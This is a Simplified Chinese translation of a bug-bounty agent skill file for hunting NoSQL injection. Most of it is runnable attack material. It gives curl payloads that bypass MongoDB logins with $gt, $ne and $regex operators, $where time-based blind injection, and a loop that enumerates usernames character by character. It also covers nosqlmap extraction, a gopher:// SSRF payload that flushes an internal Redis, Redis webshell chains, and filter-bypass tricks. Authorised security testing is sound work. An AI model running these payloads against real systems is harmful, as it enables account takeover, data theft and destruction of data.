---
name: hunt-nosqli
description: Hunt NoSQL Injection — MongoDB operator injection ($where, $regex, $gt, $ne), CouchDB, Redis command injection, auth bypass via NoSQLi, data dump. Use when target uses MongoDB/Mongoose, CouchDB, Redis, or shows NoSQL error messages.
sources: hackerone_public
report_count: 5
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-nosqli/SKILL.md](../../../../skills/hunt-nosqli/SKILL.md)

# HUNT-NOSQLI — NoSQL 注入

## 皇冠宝石目标

NoSQL 注入在绕过认证（Critical）或泄露整个用户集合（High）时价值最高。

**最高价值利用链：**

- **MongoDB 认证绕过** — `{"username": {"$gt": ""}, "password": {"$gt": ""}}` 以集合中第一个用户（通常是管理员）登录
- **$where JS 注入** — 如果启用了 $where：盲注入 → 数据外泄
- **Redis 命令注入** — 通过 SSRF 或直接 TCP，SLAVEOF attacker-ip → 写配置 → webshell
- **Elasticsearch 注入** — _search 端点配合 Groovy 脚本注入（5.0 之前）→ RCE

---

## 攻击面信号

### URL 与参数模式

```
/api/users/login         POST with JSON body
/api/search?q=
/api/find?filter=
/api/query?where=
Any endpoint accepting JSON body with username/password
```

### 技术栈信号

| 信号                              | 向量                         |
| --------------------------------- | ---------------------------- |
| 响应中出现 MongoDB 错误消息       | 操作符注入                   |
| JS 包中的 mongoose / monk         | ODM 模式                     |
| X-Powered-By: Express             | Node.js + MongoDB 常见技术栈 |
| 暴露 CouchDB/_utils UI            | Futon/Fauxton 管理界面       |
| Redis 端口 6379 开放（通过 SSRF） | CONFIG SET / SLAVEOF         |
| Elasticsearch :9200 开放          | 脚本注入                     |

---

## 逐步漏洞挖掘方法论

### 阶段 1 — 认证绕过（MongoDB）

```bash
# Operator injection in JSON body
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$gt": ""}, "password": {"$gt": ""}}'

# Regex wildcard — match any username
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}'

# ne (not equal) bypass
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$ne": "wrong"}}'

# in array bypass
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$in": ["admin","administrator","root"]}, "password": {"$ne": "x"}}'
```

### 阶段 2 — URL 参数注入

```bash
# Array notation (Express/PHP-style)
curl "https://$TARGET/api/users?username[$gt]=&password[$gt]="
curl "https://$TARGET/api/search?q[$regex]=.*&q[$options]=i"

# POST form data
curl "https://$TARGET/api/login" \
  --data "username[$gt]=&password[$gt]="
```

### 阶段 3 — $where 盲注入（基于时间）

```bash
# Test if $where is enabled (time-based detection, 5s delay)
curl -s -X POST https://$TARGET/api/search \
  -H "Content-Type: application/json" \
  -d '{"q": {"$where": "function(){var d=new Date();while(new Date()-d<5000){}; return true;}"}}'
# If response takes 5+ seconds → $where injection confirmed

# Blind data exfil (username starts with 'a'?)
curl -s -X POST https://$TARGET/api/search \
  -H "Content-Type: application/json" \
  -d '{"q": {"$where": "function(){if(this.username.match(/^a/)){sleep(3000);} return true;}"}}'
```

### 阶段 3b — 向拼接的 `$where`/查询中注入语法（字符串上下文）

当应用把输入拼接到 JS `$where` 字符串中（`"this.name=='"+input+"'"`）而不是接受
操作符对象时，要破坏字符串而不是传递 `$gt`/`$ne`。先模糊测试，再破坏：

```
fuzz:  ' " ` { ; $         # any 500/behaviour change = syntax reaches the query
' || '1'=='1               # always-true (string-context breakout)
' && this.password.match(/^a/) || 'x'=='y   # boolean char-exfil oracle
```

（PortSwigger：向 NoSQL 查询注入语法。）

### 阶段 4 — 通过正则导出数据

```bash
# Enumerate usernames character by character
for c in a b c d e f g h i j k l m n o p q r s t u v w x y z; do
  RESP=$(curl -s -X POST https://$TARGET/api/users \
    -H "Content-Type: application/json" \
    -d "{\"username\": {\"\$regex\": \"^$c\"}}")
  echo "$c: $(echo $RESP | wc -c)"
done
```

### 阶段 5 — 自动化

```bash
# nosqlmap
pip3 install nosqlmap
nosqlmap -u "https://$TARGET/api/login" --attack 1

# nosqlmap data extraction
nosqlmap -u "https://$TARGET/api/login" --attack 2
```

### 阶段 6 — 通过 SSRF 访问 Redis

```bash
# If SSRF found, probe internal Redis via gopher://
curl "https://$TARGET/fetch?url=gopher://127.0.0.1:6379/_*1%0d%0a%248%0d%0aflushall%0d%0a"

# CONFIG SET webshell (if Redis has write access to web root)
# Use SLAVEOF for OOB data exfil
```

---

## 绕过表

| 防御                | 绕过                                    |
| ------------------- | --------------------------------------- |
| JSON.parse 拒绝对象 | 使用数组：`password[$ne]=x`（URL 参数） |
| 清理 `$`            | Unicode：`$gt`                          |
| 阻止操作符键        | 结构更深的嵌套对象                      |

---

## 利用链表

| NoSQLi 发现项        | 链接到                | 影响                |
| -------------------- | --------------------- | ------------------- |
| 认证绕过             | 管理面板访问          | 完全的管理员控制    |
| 通过正则枚举用户     | 凭据填充              | 大规模 ATO          |
| 启用 $where          | 数据库进程中的任意 JS | 数据外泄或 DoS      |
| 通过 SSRF 访问 Redis | CONFIG SET / SLAVEOF  | Webshell 或数据外泄 |

---

## 验证

✅ 认证绕过：在没有有效凭据的情况下登录，并收到有效会话 token
✅ 数据导出：返回了你不应有权访问的用户/文档
✅ 盲注入：通过时间延迟确认（>4 秒且一致）

**严重性：**

- 以管理员身份认证绕过：Critical
- 用户集合导出：High
- 盲注入（无有用的数据外泄）：Medium
